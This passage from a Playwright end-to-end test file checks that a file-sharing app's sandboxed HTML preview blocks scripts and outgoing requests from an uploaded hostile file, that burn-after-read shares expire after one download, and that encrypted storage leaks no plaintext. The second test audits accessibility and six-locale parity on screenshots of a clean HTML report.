      // Partition console errors: expected Chromium CSP/sandbox blocks vs unexpected errors
      const expectedBlocks = errors.consoleErrors.filter(isExpectedSandboxBlockConsoleMessage);
      const unexpectedErrors = errors.consoleErrors.filter((m) => !isExpectedSandboxBlockConsoleMessage(m));
      securityProof.expectedChromiumSandboxCspBlocks = expectedBlocks.length;
      securityProof.unexpectedConsoleErrors = unexpectedErrors;
      expect(expectedBlocks.length).toBeGreaterThan(0);
      expect(unexpectedErrors).toEqual([]);
      expect(errors.pageErrors).toEqual([]);
      expect(errors.serverErrors).toEqual([]);

      // 5. Recipient Portal Burn-After-Read (max_downloads: 1) for Sandboxed HTML
      const meRes = await page.request.get(`${instance.baseUrl}/api/me`);
      const { csrf_token: csrf } = await meRes.json();
      const burnShareRes = await page.request.post(`${instance.baseUrl}/api/shares`, {
        headers: { 'x-distribuk-csrf': '1', 'x-csrf-token': csrf },
        data: {
          target: { type: 'single_asset', asset_id: hostileAsset.id },
          title: 'Burn-After-Read HTML Report',
          access_policy: { type: 'public_link' },
          expiration_policy: { max_downloads: 1 },
        },
      });
      expect(burnShareRes.status()).toBe(201);
      const burnShare = await burnShareRes.json();

      const recCtx = await browser.newContext({
        viewport: { width: 1440, height: 900 },
        acceptDownloads: true,
      });
      await installBlobAndXssProbes(recCtx);
      const recPage = await recCtx.newPage();
      const recErrors = attachErrorMonitors(recPage);
      let burnFetchCount = 0;
      recPage.on('request', (req) => {
        if (req.url().includes(`/api/shares/${burnShare.token}/download/`)) {
          burnFetchCount += 1;
        }
      });

      try {
        await recPage.goto(`${instance.baseUrl}/s/${burnShare.token}`, { waitUntil: 'networkidle' });
        await dismissConsentBannerIfVisible(recPage);
        await recPage.locator(`#portal-preview-btn-${hostileAsset.id}`).click();

        const confirmDlg = recPage.locator('#modal-root [role="dialog"][aria-modal="true"]');
        await expect(confirmDlg).toContainText('Use Final Download to Preview?');
        expect(burnFetchCount).toBe(0);

        await confirmDlg.getByRole('button', { name: 'Preview & Use Final Download' }).click();
        const recDialog = recPage.locator('#modal-root [role="dialog"][aria-modal="true"]');
        const recIframe = recDialog.locator('iframe.preview-html-frame');
        await expect(recIframe).toBeVisible();
        expect(await recIframe.getAttribute('sandbox')).toBe('');
        expect(await recIframe.evaluate((el) => el.contentDocument === null)).toBe(true);
        expect(burnFetchCount).toBe(1);
        await recPage.waitForTimeout(300);
        expect(spy.hits).toEqual([]);
        expect(spy.getTcpConnections()).toBe(0);

        const [recSaveDl] = await Promise.all([
          recPage.waitForEvent('download'),
          recDialog.locator('#preview-download-btn').click(),
        ]);
        expect(sha256Hex(fs.readFileSync(await recSaveDl.path()))).toBe(hostileHtmlSha);
        expect(burnFetchCount).toBe(1);

        await recPage.keyboard.press('Escape');
        await expect(recDialog).toHaveCount(0);
        await expect
          .poll(() => recPage.evaluate(() => window.__blobUrlTracker.snapshot().activeCount))
          .toBe(0);

        // Reload -> Share MUST be Exhausted (410)
        await recPage.reload({ waitUntil: 'networkidle' });
        await expect(recPage.locator('.portal-status-card')).toContainText(/Download Limit Reached|Exhausted/i);
        const retryApi = await recPage.request.get(
          `${instance.baseUrl}/api/shares/${burnShare.token}/download/${hostileAsset.id}`,
        );
        expect(retryApi.status()).toBe(410);
        securityProof.burnAfterReadHtmlGuardrailVerified = true;

        expect(await recPage.evaluate(() => window.__xss)).toBeUndefined();
        expect(recErrors.consoleErrors.filter((m) => !isExpectedSandboxBlockConsoleMessage(m))).toEqual([]);
        expect(recErrors.pageErrors).toEqual([]);
        expect(recErrors.serverErrors).toEqual([]);
      } finally {
        await recCtx.close();
      }

      // 6. Audit chain & PQ disk encryption zero plaintext leaks
      const verifyRes = await page.request.get(`${instance.baseUrl}/api/audit/verify`);
      expect((await verifyRes.json()).valid).toBe(true);
      const diskAudit = inspectDiskEncryption(instance.dataDir, [
        'Sandboxed Security Report',
        'inline-script-fetch',
        'evil.css',
      ]);
      expect(diskAudit.dbFiles).toEqual([]);
      expect(diskAudit.badMagic).toEqual([]);
      expect(diskAudit.plaintextLeaks).toEqual([]);
      securityProof.auditChainAndDiskEncryptionVerified = true;

      securityProof.xssCanaryUntouched = (await page.evaluate(() => window.__xss)) === undefined;
      expect(securityProof.xssCanaryUntouched).toBe(true);
      expect(spy.hits).toEqual([]);
      expect(spy.getTcpConnections()).toBe(0);
    } finally {
      await ownerCtx.close();
    }
  });

  test('2. Audits clean HTML visual proofs 49-52 (Desktop, View Source, Mobile 390px, Arabic RTL AAA 125%) & 6-locale parity with zero console errors', async ({
    browser,
  }) => {
    const audits = [];
    const locales = ['en', 'es', 'fr', 'de', 'ja', 'ar'];

    const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    const page = await ctx.newPage();
    const errors = attachErrorMonitors(page);

    try {
      await page.goto(instance.baseUrl, { waitUntil: 'networkidle' });
      await signInWithGoogle(page, 'alice@acme.test', { paceMs: 120 });
      await dismissConsentBannerIfVisible(page);

      // Upload clean visual-proof HTML briefing
      await page.locator('input[type="file"]').setInputFiles([
        {
          name: 'quarterly-security-report.html',
          mimeType: 'text/html',
          buffer: CLEAN_REPORT_HTML_BUF,
        },
      ]);
      await expect(page.locator('#assets-table-host tbody tr', { hasText: 'quarterly-security-report.html' })).toHaveCount(1);
      await dismissAllToasts(page);

      const assetsRes = await page.request.get(`${instance.baseUrl}/api/assets`);
      const { assets } = await assetsRes.json();
      const reportAsset = assets.find((a) => a.filename === 'quarterly-security-report.html');
      expect(reportAsset).toBeTruthy();

      const dialog = page.locator('#modal-root [role="dialog"][aria-modal="true"]');

      // Screenshot 49: Desktop 1440px Sandboxed HTML Rendered View
      await page.locator(`#dash-preview-btn-${reportAsset.id}`).click();
      const reportFrame = dialog.locator('iframe.preview-html-frame');
      await expect(reportFrame).toBeVisible();
      expect(await reportFrame.getAttribute('sandbox')).toBe('');
      expect(await reportFrame.evaluate((el) => el.contentDocument === null)).toBe(true);
      await waitForNextFrames(page);
      const a49 = await measureSandboxedHtmlUx(page, 'sandboxed-html-rendered-1440', {
        hasSandboxedIframe: true,
      });
      a49.screenshot = '49-sandboxed-html-rendered-1440.png';
      await page.screenshot({ path: path.join(PROOFS_SCREENSHOTS_DIR, a49.screenshot), fullPage: false });
      audits.push(a49);

      // Screenshot 50: Desktop 1440px Sandboxed HTML View Source Mode
      await dialog.locator('#preview-html-source-btn').click();
      await expect(dialog.locator('pre.preview-code-pre')).toBeVisible();
      await expect(dialog.locator('iframe.preview-html-frame')).toHaveCount(0);
      const a50 = await measureSandboxedHtmlUx(page, 'sandboxed-html-view-source-1440', {
        hasSandboxedIframe: false,
      });
      a50.screenshot = '50-sandboxed-html-view-source-1440.png';
      await page.screenshot({ path: path.join(PROOFS_SCREENSHOTS_DIR, a50.screenshot), fullPage: false });
      audits.push(a50);

      await page.keyboard.press('Escape');
      await expect(dialog).toHaveCount(0);

      // 6-locale parity sweep across Sandboxed View + View Source
      let totalMissingI18nKeys = 0;
      for (const loc of locales) {
        await page.locator('.lang-select').first().selectOption(loc);
        await waitForNextFrames(page);
        await page.locator(`#dash-preview-btn-${reportAsset.id}`).click();
        await expect(dialog.locator('iframe.preview-html-frame')).toBeVisible();
        await dialog.locator('#preview-html-source-btn').click();
        await expect(dialog.locator('pre.preview-code-pre')).toBeVisible();
        const missing = await page.evaluate(() => Array.from(window.__distribukMissingI18nKeys || []));
        totalMissingI18nKeys += missing.length;
        expect(missing, `Missing i18n keys in locale ${loc}`).toEqual([]);
        await page.keyboard.press('Escape');
        await expect(dialog).toHaveCount(0);
      }

      // Screenshot 52: Desktop 1440px Arabic RTL + High-Contrast AAA + 125% Scale (View Source)
      // (already in Arabic 'ar' from loop above!)
      await page.evaluate(() => {
        document.documentElement.setAttribute('data-contrast', 'high');
        document.documentElement.setAttribute('data-font-scale', '125');
      });
      await waitForNextFrames(page);
      await page.locator(`#dash-preview-btn-${reportAsset.id}`).click();
      await expect(dialog.locator('iframe.preview-html-frame')).toBeVisible();
      await dialog.locator('#preview-html-source-btn').click();
      await expect(dialog.locator('pre.preview-code-pre')).toBeVisible();
      const a52 = await measureSandboxedHtmlUx(page, 'sandboxed-html-arabic-rtl-aaa-125', {
        hasSandboxedIframe: false,
      });
      a52.screenshot = '52-sandboxed-html-arabic-rtl-aaa-125.png';
      await page.screenshot({ path: path.join(PROOFS_SCREENSHOTS_DIR, a52.screenshot), fullPage: false });
      audits.push(a52);
      await page.keyboard.press('Escape');
      await expect(dialog).toHaveCount(0);

      // Screenshot 51: Mobile 390px Sandboxed HTML Rendered View (English Standard)
      await page.evaluate(() => {
        document.documentElement.removeAttribute('data-contrast');
        document.documentElement.removeAttribute('data-font-scale');
      });
      await page.locator('.lang-select').first().selectOption('en');
      await page.setViewportSize({ width: 390, height: 844 });
      await waitForNextFrames(page);
      await page.locator(`#dash-preview-btn-${reportAsset.id}`).click();
      await expect(dialog.locator('iframe.preview-html-frame')).toBeVisible();
      const a51 = await measureSandboxedHtmlUx(page, 'sandboxed-html-mobile-390', {
        hasSandboxedIframe: true,
      });
      a51.screenshot = '51-sandboxed-html-mobile-390.png';
      await page.screenshot({ path: path.join(PROOFS_SCREENSHOTS_DIR, a51.screenshot), fullPage: false });
      audits.push(a51);
      await page.keyboard.press('Escape');
      await expect(dialog).toHaveCount(0);

      audits.sort((a, b) => a.screenshot.localeCompare(b.screenshot));

      // Playwright's browser instrumentation attaches an internal utility hook to every
      // new frame; Chromium's `sandbox=""` rightly blocks that script in `about:srcdoc`.
      // Assert ZERO other console errors (including ZERO CSP violations on clean HTML).
      const playwrightAboutSrcdocBootstrapMsg =
        "Blocked script execution in 'about:srcdoc' because the document's frame is sandboxed and the 'allow-scripts' permission is not set.";
      const cleanAppConsoleErrors = errors.consoleErrors.filter(
        (m) => m !== playwrightAboutSrcdocBootstrapMsg,
      );

      const summary = {
        generatedAt: new Date().toISOString(),
        localesChecked: locales,
        totalMissingI18nKeys,
        viewsAudited: audits.length,
        totalAxeViolations: audits.reduce((s, a) => s + a.axeViolations.length, 0),
        overflowViews: audits.filter((a) => a.overflow.hasHorizontalOverflow).map((a) => a.label),
        topbarCollisions: audits.filter((a) => a.topbarCollisions.length > 0).map((a) => a.label),
        modalOverflowIssues: audits
          .filter((a) => a.modalIssues.length > 0)
          .map((a) => ({ label: a.label, issues: a.modalIssues })),
        typographyFailures: audits.filter((a) => !a.typography.hierarchyValid).map((a) => a.label),
        totalSmallTapTargets: audits.reduce((s, a) => s + a.smallTargets.length, 0),
        playwrightSandboxBootstrapBlocks: errors.consoleErrors.length - cleanAppConsoleErrors.length,
        consoleErrors: cleanAppConsoleErrors,
        pageErrors: errors.pageErrors,
        serverErrors: errors.serverErrors,
        securityProof,
        audits,
      };

      fs.writeFileSync(
        path.join(PROOFS_DIR, 'sandboxed-html-preview-metrics.json'),
        JSON.stringify(summary, null, 2),
      );

      expect(
        summary.totalAxeViolations,
        JSON.stringify(audits.map((a) => ({ l: a.label, v: a.axeViolations }))),
      ).toBe(0);
      expect(summary.overflowViews).toEqual([]);
      expect(summary.topbarCollisions).toEqual([]);
      expect(summary.modalOverflowIssues).toEqual([]);
      expect(summary.typographyFailures).toEqual([]);
      expect(
        summary.totalSmallTapTargets,
        JSON.stringify(audits.map((a) => ({ l: a.label, s: a.smallTargets }))),
      ).toBe(0);
      expect(summary.totalMissingI18nKeys).toBe(0);
      expect(summary.consoleErrors).toEqual([]);
      expect(summary.pageErrors).toEqual([]);
      expect(summary.serverErrors).toEqual([]);
    } finally {
      await ctx.close();
    }
  });
});
